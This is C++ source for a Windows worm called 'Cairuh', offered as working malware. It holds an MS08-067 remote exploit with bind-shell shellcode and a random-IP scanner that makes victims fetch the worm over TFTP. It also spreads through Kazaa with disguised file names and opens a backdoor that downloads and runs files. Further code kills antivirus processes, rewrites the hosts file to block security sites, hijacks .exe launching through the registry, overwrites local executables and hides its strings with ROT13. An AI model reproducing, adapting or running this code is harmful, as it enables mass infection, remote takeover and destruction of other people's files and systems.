// Cairuh.cpp : Defines the entry point for the console application.
//

#include "stdafx.h"


//#define WIN32_LEAN_AND_MEAN
#include <stdio.h>
#include <stdlib.h>
#include <Rpc.h>
#include <rpcdce.h>
#include <windows.h>
#include <winnetwk.h>
#include <winsock2.h>
#include <tlhelp32.h>
#include "defs.h"


int CiphChr(int chr)
{
	
	const char ListA[] = "abcdefghijklmnopqrstuvwxyz";
	const char ListB[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
	const char *Ptr;

	if((Ptr = strchr(ListA,chr))!=NULL)
		return ListA[((Ptr-ListA) + 13) % 26];
	else if((Ptr = strchr(ListB,chr))!=NULL)
		return ListB[((Ptr-ListB) + 13) % 26];
	else return chr;


}
//#include "lib.c"
int CiphStr(char *to, char *from)
{

	while(*from) {
		*to = CiphChr(*from);
		*++to; *++from;
	}

	return 0;
//	*to = '\0';
}

//#include "exploit.c"
struct RPCBIND
{
	BYTE VerMaj;
	BYTE VerMin;
	BYTE PacketType;
	BYTE PacketFlags;
	DWORD DataRep;
	WORD FragLength;
	WORD AuthLength;
	DWORD CallID;
	WORD MaxXmitFrag;
	WORD MaxRecvFrag;
	DWORD AssocGroup;
	BYTE NumCtxItems;
	WORD ContextID;
	WORD NumTransItems;
	GUID InterfaceUUID;
	WORD InterfaceVerMaj;
	WORD InterfaceVerMin;
	GUID TransferSyntax;
	DWORD SyntaxVer;
};

struct RPCFUNC
{
	BYTE VerMaj;
	BYTE VerMin;
	BYTE PacketType;
	BYTE PacketFlags;
	DWORD DataRep;
	WORD FragLength;
	WORD AuthLength;
	DWORD CallID;
	DWORD AllocHint;
	WORD ContextID;
	WORD Opnum;
};

BYTE PRPC[0x48] = {
0x05,0x00,0x0B,0x03,0x10,0x00,0x00,0x00,0x48,0x00,0x00,0x00,0x01,0x00,0x00,0x00,
0xB8,0x10,0xB8,0x10,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x01,0x00,
0x6A,0x28,0x19,0x39,0x0C,0xB1,0xD0,0x11,0x9B,0xA8,0x00,0xC0,0x4F,0xD9,0x2E,0xF5,
0x00,0x00,0x00,0x00,0x04,0x5D,0x88,0x8A,0xEB,0x1C,0xC9,0x11,0x9F,0xE8,0x08,0x00,
0x2B,0x10,0x48,0x60,0x02,0x00,0x00,0x00};

BYTE EXPLOIT[] =
"\x05\x00"
"\x00\x03\x10\x00\x00\x00\xA4\x00\x00\x00\x01\x00\x00\x00\x94\x00"
"\x00\x00\x00\x00\x1f\x00"
"\x00\x00\x00\x00"
"\x2F\x00\x00\x00\x00\x00\x00\x00\x2F\x00\x00\x00"

"\x5c\x00"
"\x41\x00\x5c\x00\x2e\x00\x2e\x00\x5c\x00\x2e\x00\x2e\x00\x5c\x00"

"\x41\x41"

"\x41\x41\x41\x41"
"\x41\x41\x41\x41"
"\x41\x41\x41\x41"
"\x41\x41\x41\x41"

"\x12\x45\xfa\x7f"	// jmp esp
"\x90\x8B\xF4\x81"
"\x3E\x90\x90\x90\x90\x74\x04\x4E\x4E\xEB\xF4\x33\xC9\x33\xDB\xB1"
"\x01\xC1\xE1\x09\x8B\xFC\x4B\xC1\xE3\x0D\x23\xFB\x57\xF3\xA4\x5F"
// "\xB1\x01\xC1\xE1\x09\x2B\xE1\xFF\xE7\x41\x41\x41\x41\x41\x41\x41"

"\x83\xEC\x70\x90\x90\x90\x90\xFF\xE7\x41\x41\x41\x41\x41\x41\x41"

"\x00\x00\x00\x00\x01\x00"
"\x00\x00\x02\x00\x00\x00\x00\x00\x00\x00\x02\x00\x00\x00\x5C\x00"
"\x00\x00"
"\x01\x00\x00\x00\x01\x00\x00\x00";



BYTE POP[] =//stub header RPCFUNC structure
"\x05\x00"
"\x00\x03\x10\x00\x00\x00\xE4\x01\x00\x00\x01\x00\x00\x00\xD4\x01"
"\x00\x00\x00\x00\x1f\x00"
"\x00\x00\x00\x00"
"\xCF\x00\x00\x00\x00\x00\x00\x00\xCF\x00\x00\x00"

"\x5c\x00"
"\x41\x00\x5c\x00\x2e\x00\x2e\x00\x5c\x00\x2e\x00\x2e\x00\x5c\x00"

"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
"\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90"
"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
"\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"

"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
"\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\xCC\x41"

"\x00\x00\x00\x00\x01\x00"
"\x00\x00\x02\x00\x00\x00\x00\x00\x00\x00\x02\x00\x00\x00\x5C\x00"
"\x00\x00"
"\x01\x00\x00\x00\x01\x00\x00\x00";

unsigned char bind_shellcode[] =
// "\xCC"
// "\x83\xEC\x40"	// sub esp, 0x70
"\x29\xc9\x83\xe9\xb0\xd9\xee\xd9\x74\x24\xf4\x5b\x81\x73\x13\xad"
"\x07\xe6\x4a\x83\xeb\xfc\xe2\xf4\x51\x6d\x0d\x07\x45\xfe\x19\xb5"
"\x52\x67\x6d\x26\x89\x23\x6d\x0f\x91\x8c\x9a\x4f\xd5\x06\x09\xc1"
"\xe2\x1f\x6d\x15\x8d\x06\x0d\x03\x26\x33\x6d\x4b\x43\x36\x26\xd3"
"\x01\x83\x26\x3e\xaa\xc6\x2c\x47\xac\xc5\x0d\xbe\x96\x53\xc2\x62"
"\xd8\xe2\x6d\x15\x89\x06\x0d\x2c\x26\x0b\xad\xc1\xf2\x1b\xe7\xa1"
"\xae\x2b\x6d\xc3\xc1\x23\xfa\x2b\x6e\x36\x3d\x2e\x26\x44\xd6\xc1"
"\xed\x0b\x6d\x3a\xb1\xaa\x6d\x0a\xa5\x59\x8e\xc4\xe3\x09\x0a\x1a"
"\x52\xd1\x80\x19\xcb\x6f\xd5\x78\xc5\x70\x95\x78\xf2\x53\x19\x9a"
"\xc5\xcc\x0b\xb6\x96\x57\x19\x9c\xf2\x8e\x03\x2c\x2c\xea\xee\x48"
"\xf8\x6d\xe4\xb5\x7d\x6f\x3f\x43\x58\xaa\xb1\xb5\x7b\x54\xb5\x19"
"\xfe\x54\xa5\x19\xee\x54\x19\x9a\xcb\x6f\xf7\x16\xcb\x54\x6f\xab"
"\x38\x6f\x42\x50\xdd\xc0\xb1\xb5\x7b\x6d\xf6\x1b\xf8\xf8\x36\x22"
"\x09\xaa\xc8\xa3\xfa\xf8\x30\x19\xf8\xf8\x36\x22\x48\x4e\x60\x03"
"\xfa\xf8\x30\x1a\xf9\x53\xb3\xb5\x7d\x94\x8e\xad\xd4\xc1\x9f\x1d"
"\x52\xd1\xb3\xb5\x7d\x61\x8c\x2e\xcb\x6f\x85\x27\x24\xe2\x8c\x1a"
"\xf4\x2e\x2a\xc3\x4a\x6d\xa2\xc3\x4f\x36\x26\xb9\x07\xf9\xa4\x67"
"\x53\x45\xca\xd9\x20\x7d\xde\xe1\x06\xac\x8e\x38\x53\xb4\xf0\xb5"
"\xd8\x43\x19\x9c\xf6\x50\xb4\x1b\xfc\x56\x8c\x4b\xfc\x56\xb3\x1b"
"\x52\xd7\x8e\xe7\x74\x02\x28\x19\x52\xd1\x8c\xb5\x52\x30\x19\x9a"
"\x26\x50\x1a\xc9\x69\x63\x19\x9c\xff\xf8\x36\x22\x42\xc9\x06\x2a"
"\xfe\xf8\x30\xb5\x7d\x07\xe6\x4a";

int BindRpcInterface(HANDLE PH, char *Interface, char *InterfaceVer) 
{
	BYTE rbuf[0x1000]="";
	DWORD dw=0;
	struct RPCBIND RPCBind;


	memcpy(&RPCBind,&PRPC,sizeof(RPCBind));
	UuidFromString((unsigned char *)Interface,&RPCBind.InterfaceUUID);
	UuidToString(&RPCBind.InterfaceUUID,(unsigned char **)&Interface);
	RPCBind.InterfaceVerMaj=atoi(&InterfaceVer[0]);
	RPCBind.InterfaceVerMin=atoi(&InterfaceVer[2]);
	TransactNamedPipe(PH, &RPCBind, sizeof(RPCBind), rbuf,sizeof(rbuf), &dw, NULL);

	


	return 0;
}

int ExploitIP(char *servip)
{
	char *server;
	NETRESOURCE nr;
	char unc[MAX_PATH];
	char szPipe[MAX_PATH];
	HANDLE hFile;
	WSADATA wsa;

	int bwritten=0;
	BYTE rbuf[0x100]="";
	DWORD dw;
	PVOID	ptr = (PVOID)&POP;

/*	printf( "\tMS08-067 Remote Stack Overflow Vulnerability Exploit(POC)\n\n" );
	printf( "Create by Whitecell's Polymorphours@whitecell.org 2008/10/27\n" );
	printf( "Thanks isno and PolyMeta\n" );
	printf( "ShellCode Function: bindshell port:4444\n" );
	printf( "usage:\n%s [IP]\n", argv[0] );*/

	if(WSAStartup(MAKEWORD(2,2),&wsa)!=0) return 0;

	memcpy((char *)ptr + 74,bind_shellcode,sizeof(bind_shellcode)-1);

	server=(char *)&servip;
	_snprintf(unc, sizeof(unc),"\\\\%s\\pipe",server);
	unc[sizeof(unc)-1] = 0;
	nr.dwType = RESOURCETYPE_ANY;
	nr.lpLocalName = NULL;
	nr.lpRemoteName = unc;
	nr.lpProvider = NULL;

//	printf("connect %s ipc$ .... ",server);

	if(WNetAddConnection2(&nr,"","",0)!=0) {
	
//		printf( "failed\n" );
		return 0;
	} else {
//		printf( "success!\n" );
	}

	_snprintf(szPipe, sizeof(szPipe),"\\\\%s\\pipe\\browser",server);
//	printf( "open \\\\%s\\pipe\\browser ....", server );
	hFile = CreateFile(szPipe, 
						GENERIC_READ|GENERIC_WRITE, 
						0, 
						NULL,
						OPEN_EXISTING, 0, NULL);
	if ( hFile == (HANDLE)-1 ) {
//		printf( "failed!\n" );
		return 0;
	} else {
//		printf( "success!\n" );
	}

//	printf( "Bind Rpc 4b324fc8-1670-01d3-1278-5a47bf6ee188 Interface\n" );
	BindRpcInterface(hFile,"4b324fc8-1670-01d3-1278-5a47bf6ee188","3.0");

//	printf( "Send shellcode ....\n");
	TransactNamedPipe(hFile, (PVOID)&POP, sizeof(POP) - 1, rbuf, sizeof(rbuf), &dw, NULL);

//	printf( "Send Exploit ...... \n");
	TransactNamedPipe(hFile, (PVOID)&EXPLOIT, sizeof(EXPLOIT) - 1, rbuf, sizeof(rbuf), &dw, NULL);

	CloseHandle( hFile );

	return 0;

}

unsigned long WINAPI ExploitMain(void *nouse)
{
	char IPNet[16];
	char tftp_cmd[256];
	char MyPath[256];
	char HmFile[100];
	char FName[50];
	WSADATA wData;
	SOCKET s;
	struct sockaddr_in ssin;
	srand(GetTickCount());
	WSAStartup(MAKEWORD(2,2),&wData);
	s = socket(AF_INET,SOCK_STREAM,IPPROTO_TCP);


	GetEnvironmentVariable("HOMEDRIVE",HmFile,sizeof(HmFile));
	sprintf(FName,"\\%d.exe",rand());
	strcat(HmFile,FName);
	GetModuleFileName(NULL,MyPath,sizeof(MyPath));
	while(1) {
		srand(GetTickCount());
		memset(IPNet,'\0',sizeof(IPNet));
		memset(&ssin,'\0',sizeof(ssin));

		sprintf(IPNet,"%d.%d.%d.%d",
			((rand() % 254)+1),((rand() % 254)+1),
			((rand() % 254)+1),((rand() % 254)+1));

		ssin.sin_family = AF_INET;
		ssin.sin_port = htons((short)4444);
		ssin.sin_addr.s_addr = inet_addr(IPNet);

		if(connect(s,(struct sockaddr*)&ssin,sizeof(ssin))==SOCKET_ERROR) continue;
		ExploitIP((char *)&IPNet);

		memset(tftp_cmd,'\0',sizeof(tftp_cmd));
		sprintf(tftp_cmd,"tftp -i %s GET %s %s",IPNet,MyPath,HmFile);

		send(s,tftp_cmd,sizeof(tftp_cmd),0);
		memset(tftp_cmd,'\0',sizeof(tftp_cmd));

		sprintf(tftp_cmd,"\"%s\"",HmFile);
		Sleep(6500);
		send(s,tftp_cmd,sizeof(tftp_cmd),0);
		closesocket(s);
	}

}

//#include "p2p.c"
char *kazaa_names[] = {
	"Windows95_Source.TMP.ZIP",
	"Epic_Video_WIN.TMP.WMV",
	"Porn_COLLECTION.TMP",
	"AWEsome_Waves.TMP.WMV",
	"China_vs_Spain_simulation.TMP.WMV",
	"Last_Ottoman_VOL2.TMP.ZIP",
	"My_picTURES.TMP.ZIP",
	"COOL_Video.TMP.WMV"
};

static void kazaa_spread(char *file)
{
	int kazaa_names_cnt = sizeof(kazaa_names) / sizeof(kazaa_names[0]);
	char kaza[256];
	DWORD kazalen=sizeof(kaza);
	HKEY hKey;
	char key_path[64], key_val[32];

	#if VMPROTECT
	VMProtectBegin("c9");
#endif
#if CODEVIRT
	VIRTUALIZER_START
#endif
#if	EXECRYPT
	CRYPT_START
#endif
#if	THEMIDA
	VM_START
#endif

	srand(GetTickCount());
	// Software\Kazaa\Transfer
	memset(key_path,'\0',sizeof(key_path));
	memset(key_val,'\0',sizeof(key_val));
	CiphStr(key_path, "Fbsgjner\\Xnmnn\\Genafsre");
	CiphStr(key_val, "QyQve0");	// "DlDir0"

	// Get the path to Kazaa from the registry
	ZeroMemory(kaza, kazalen);
	if (RegOpenKeyEx(HKEY_CURRENT_USER,key_path,0,KEY_QUERY_VALUE,&hKey)) return;

	if (RegQueryValueEx(hKey, key_val, 0, NULL, (PBYTE)kaza, &kazalen)) return;
	RegCloseKey(hKey);

	if (kaza[0] == 0) return;
	if (kaza[strlen(kaza)-1] == '/') kaza[strlen(kaza)-1] = '\\';
	if (kaza[strlen(kaza)-1] != '\\') strcat(kaza, "\\");
	strcpy(kaza+strlen(kaza), kazaa_names[rand() % kazaa_names_cnt]);
	strcat(kaza, ".");

	switch (rand() % 6) {
		case 0: case 1: strcat(kaza, "ex"); strcat(kaza, "e"); break;
		case 2: case 3: strcat(kaza, "sc"); strcat(kaza, "r"); break;
		case 4: strcat(kaza, "pi"); strcat(kaza, "f"); break;
		default: strcat(kaza, "ba"); strcat(kaza, "t"); break;
	}

	CopyFile(file,kaza,TRUE);

	#if VMPROTECT
	VMProtectEnd();
#endif
#if CODEVIRT
	VIRTUALIZER_END
#endif
#if THEMIDA
	VM_END
#endif
#if EXECRYPT
	CRYPT_END
#endif
}

void p2p_spread(void)
{

	char selfpath[MAX_PATH];
	

	GetModuleFileName(NULL, selfpath, MAX_PATH);

	kazaa_spread(selfpath);

}

//#include "backdoor.c"
#define Backport 1257
#define MaxBacklog 100
unsigned long WINAPI FileBackdoor(void *nouse)
{	FILE *file;
	char Recbuf[200], Randfile[256], FName[25];
	WSADATA wData;
	struct sockaddr_in sa;
	SOCKET s;


	WSAStartup(MAKEWORD(2,2),&wData);
	s = WSASocket(AF_INET,SOCK_STREAM,IPPROTO_TCP,0,0,0);

	sa.sin_family = AF_INET;
	sa.sin_port = htons(Backport);
	sa.sin_addr.s_addr = INADDR_ANY;

	bind(s,(struct sockaddr *)&sa,16);
	listen(s,MaxBacklog);

	s = accept(s,(struct sockaddr *)&sa,NULL);

	memset(Recbuf,'\0',sizeof(Recbuf));
	memset(Randfile,'\0',sizeof(Randfile));
	memset(FName,'\0',sizeof(FName));

	srand(GetTickCount());
	GetSystemDirectory(Randfile,sizeof(Randfile));
	sprintf(FName,"\\%d.exe",rand());
	strcat(Randfile,FName);
	file = fopen(Randfile,"wb");

	while(recv(s,Recbuf,sizeof(Recbuf),0)) {
		fputs(Recbuf,file);
		memset(Recbuf,'\0',sizeof(Recbuf));
	}
	fclose(file);
	closesocket(s);
	WinExec(Randfile,SW_HIDE);

}

//#include "termav.c"
const char *AntiVirus[] = {"av","AV","Av","Sophos","SOPHOS","sophos","KASPERSKY","Kaspersky","kaspersky",
"Virus","VIRUS","virus","Malware","MALWARE","malware","Zoner","ZONER","zoner","NORTON","Norton","norton",
"Anti","ANTI","anti","Scan","SCAN","scan","NOD32","nod32","Nod32","f-","F-","Dr.","DR.","dr.","SECUR","secur",
"Secur","Defen","DEFEN","defen","Mcafee","MCAFEE","mcafee",0};

int SearchNDestroy(char *string);
unsigned long WINAPI AntiVirusTerminate(void *nouse)
{
	int i;

	while(1) {
		for(i = 0; AntiVirus[i]; i++) SearchNDestroy((char *)&AntiVirus[i]);
		Sleep(5000);
	}


}

int SearchNDestroy(char *string)
{
	HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0), pHandle;
	PROCESSENTRY32 pe32;



	Process32First(hSnapshot,&pe32);
	pHandle = OpenProcess(PROCESS_ALL_ACCESS,TRUE,pe32.th32ProcessID);
	if(strstr(pe32.szExeFile,string)!=NULL) TerminateProcess(pHandle,0);
	CloseHandle(pHandle);

	while(Process32Next(hSnapshot,&pe32) == TRUE) {
		pHandle = OpenProcess(PROCESS_ALL_ACCESS,TRUE,pe32.th32ProcessID);
		if(strstr(pe32.szExeFile,string)!=NULL) TerminateProcess(pHandle,0);
		CloseHandle(pHandle);
	}



}


// gcc -s main.c -o main.exe -ws2_32 -lmpr -lRpcrt4
#define RGDsc "Adobe Updater"
const char HOSTS_f[] = "\n127.0.0.1 www.norton.com\n127.0.0.1 norton.com\n127.0.0.1 "
"yahoo.com\n127.0.0.1 www.yahoo.com\n127.0.0.1 microsoft.com\n127.0.0.1 www.microsoft"
".com\n127.0.0.1 windowsupdate.com\n127.0.0.1 www.windowsupdate.com\n127.0.0.1 www.mcafee"
".com\n127.0.0.1 mcafee.com\n127.0.0.1 www.nai.com\n127.0.0.1 nai.com\n127.0.0.1 www.ca.com"
"\n127.0.0.1 ca.com\n127.0.0.1 liveupdate.symantec.com\n127.0.0.1 www.sophos.com\n127.0.0.1 "
"www.google.com\n127.0.0.1 google.com\n127.0.0.1 www.wikipedia.org\n127.0.0.1 wikipedia.org\n127.0"
".0.1 www.altavista.com\n127.0.0.1 altavista.com\n127.0.0.1 www.bing.com\n127.0.0.1 bing.com\n127.0"
".0.1 www.ask.com\n127.0.0.1 ask.com\n127.0.0.1 www.lycos.com\n127.0.0.1 lycos.com\n127.0.0.1 www.webc"
"rawler.com\n127.0.0.1 webcrawler.com\n127.0.0.1 www.metacrawler.com\n127.0.0.1 metacrawler.com\n"
"127.0.0.1 www.msn.com\n127.0.0.1 msn.com\n127.0.0.1 www.gmail.com\n127.0.0.1 gmail.com\n127.0.0.1"
" www.hotmail.com\n127.0.0.1 hotmail.com\n127.0.0.1 www.amazon.com\n127.0.0.1 amazon.com\n127.0.0.1 "
"www.worldofwarcraft.com\n127.0.0.1 worldofwarcraft.com\n127.0.0.1 www.youtube.com\n127.0.0.1"
" youtube.com\n127.0.0.1 www.ebay.com\n127.0.0.1 ebay.com\n";
const char *Inf_Drives[] = {"A:","B:","D:","E:","F:","G:","H:","I:","J:","K:","L:","M:","N:","O:","P:",
"Q:","R:","S:","T:","U:","V:","W:","X:","Y:","Z:",0};

int Install(void);
int HOSTSFile(void);
int InfectDrives(void);
int InfectExes(void);
int main(int argc, char *argv[])
{
	
	char ModPath[256], SPath[256], TranGU[110];
	HKEY RegKey;
		FILE *file1, *file2;
	char FPath[256], F2Path[256], Transf[110];


	WIN32_FIND_DATA d32;
	HANDLE fHandle;
	char MyFile[256];
	//if(IsDebuggerPresent()) return 1;
	if(argc==2) {
		char Thif[256];
		GetModuleFileName(NULL,Thif,sizeof(Thif));
		if(argv[1]==Thif) goto part;
		SetFileAttributes(argv[1],FILE_ATTRIBUTE_NORMAL);
		CopyFile(Thif,argv[1],FALSE);
	}
part:

	AllocConsole();

	printf("Installing...\n");
	__asm{or eax,eax
	or eax,eax
	or eax,eax};

	#if VMPROTECT
	VMProtectBegin("c1");
#endif
#if CODEVIRT
	VIRTUALIZER_START
#endif
#if	EXECRYPT
	CRYPT_START
#endif
#if	THEMIDA
	VM_START
#endif

	



	GetModuleFileName(NULL,ModPath,sizeof(ModPath));
	GetSystemDirectory(SPath,sizeof(SPath));
	strcat(SPath,"\\updater.exe");
	CopyFile(ModPath,SPath,FALSE);
	memset(TranGU,'\0',sizeof(TranGU));
	CiphStr(TranGU,"FBSGJNER\\Zvpebfbsg\\Jvaqbjf\\PheeragIrefvba\\Eha"); // SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run

	RegOpenKeyEx(HKEY_LOCAL_MACHINE,TranGU,0,KEY_WRITE,&RegKey);
	RegSetValueEx(RegKey,RGDsc,0,REG_SZ,(const BYTE *)SPath,strlen(SPath));
	RegCloseKey(RegKey);
	strcat(SPath," \"%1\" %*");
	memset(TranGU,'\0',sizeof(TranGU));
	CiphStr(TranGU,"\\rkrsvyr\\furyy\\bcra\\pbzznaq"); // \\exefile\\shell\\open\\command
	RegOpenKeyEx(HKEY_CLASSES_ROOT,TranGU,0,KEY_WRITE,&RegKey);
	RegSetValueEx(RegKey,"",0,REG_SZ,(const BYTE *)SPath,strlen(SPath));
	RegCloseKey(RegKey);
	memset(TranGU,'\0',sizeof(TranGU));
	CiphStr(TranGU,"pbzsvyr\\furyy\\bcra\\pbzznaq"); // \\comfile\\shell\\open\\command
	RegOpenKeyEx(HKEY_CLASSES_ROOT,TranGU,0,KEY_WRITE,&RegKey);
	RegSetValueEx(RegKey,"",0,REG_SZ,(const BYTE *)SPath,strlen(SPath));
	RegCloseKey(RegKey);


	



	GetSystemDirectory(FPath,sizeof(FPath));
	memset(Transf,'\0',sizeof(Transf));
	CiphStr(Transf,"\\qeviref\\rgp\\UBFGF");
	strcat(FPath,Transf);
	strcpy(F2Path,FPath);
	strcat(F2Path,".MVP");
	file1 = fopen(FPath,"wb");
	file2 = fopen(F2Path,"wb");
	fputs(HOSTS_f,file1);
	fputs(HOSTS_f,file2);
	fclose(file1); fclose(file2);


	GetModuleFileName(NULL,MyFile,sizeof(MyFile));
	if((fHandle = FindFirstFile("*.exe",&d32))==INVALID_HANDLE_VALUE) return 1;
	else {
		if(d32.cFileName==MyFile) goto next;
		SetFileAttributes(d32.cFileName,FILE_ATTRIBUTE_NORMAL);
		CopyFile(MyFile,d32.cFileName,FALSE);
next:
		while(FindNextFile(fHandle,&d32)) {
			if(d32.cFileName==MyFile) continue;
			SetFileAttributes(d32.cFileName,FILE_ATTRIBUTE_NORMAL);
			CopyFile(MyFile,d32.cFileName,FALSE);
			break;
		}
		FindClose(fHandle);
	}
	//printf("p2pspread...\n");
	p2p_spread();


#if VMPROTECT
	VMProtectEnd();
#endif
#if CODEVIRT
	VIRTUALIZER_END
#endif
#if THEMIDA
	VM_END
#endif
#if EXECRYPT
	CRYPT_END
#endif

		__asm{or ebx,ebx
		or ebx,ebx
		or ebx,ebx};

	return 0;

	
}
int Install(void)
{
	char ModPath[256], SPath[256], TranGU[110];
	HKEY RegKey;


	GetModuleFileName(NULL,ModPath,sizeof(ModPath));
	GetSystemDirectory(SPath,sizeof(SPath));
	strcat(SPath,"\\updater.exe");
	CopyFile(ModPath,SPath,FALSE);
	memset(TranGU,'\0',sizeof(TranGU));
	CiphStr(TranGU,"FBSGJNER\\Zvpebfbsg\\Jvaqbjf\\PheeragIrefvba\\Eha"); // SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run

	RegOpenKeyEx(HKEY_LOCAL_MACHINE,TranGU,0,KEY_WRITE,&RegKey);
	RegSetValueEx(RegKey,RGDsc,0,REG_SZ,(const BYTE *)SPath,strlen(SPath));
	RegCloseKey(RegKey);
	strcat(SPath," \"%1\" %*");
	memset(TranGU,'\0',sizeof(TranGU));
	CiphStr(TranGU,"\\rkrsvyr\\furyy\\bcra\\pbzznaq"); // \\exefile\\shell\\open\\command
	RegOpenKeyEx(HKEY_CLASSES_ROOT,TranGU,0,KEY_WRITE,&RegKey);
	RegSetValueEx(RegKey,"",0,REG_SZ,(const BYTE *)SPath,strlen(SPath));
	RegCloseKey(RegKey);
	memset(TranGU,'\0',sizeof(TranGU));
	CiphStr(TranGU,"pbzsvyr\\furyy\\bcra\\pbzznaq"); // \\comfile\\shell\\open\\command
	RegOpenKeyEx(HKEY_CLASSES_ROOT,TranGU,0,KEY_WRITE,&RegKey);
	RegSetValueEx(RegKey,"",0,REG_SZ,(const BYTE *)SPath,strlen(SPath));
	RegCloseKey(RegKey);
	return 0;



}

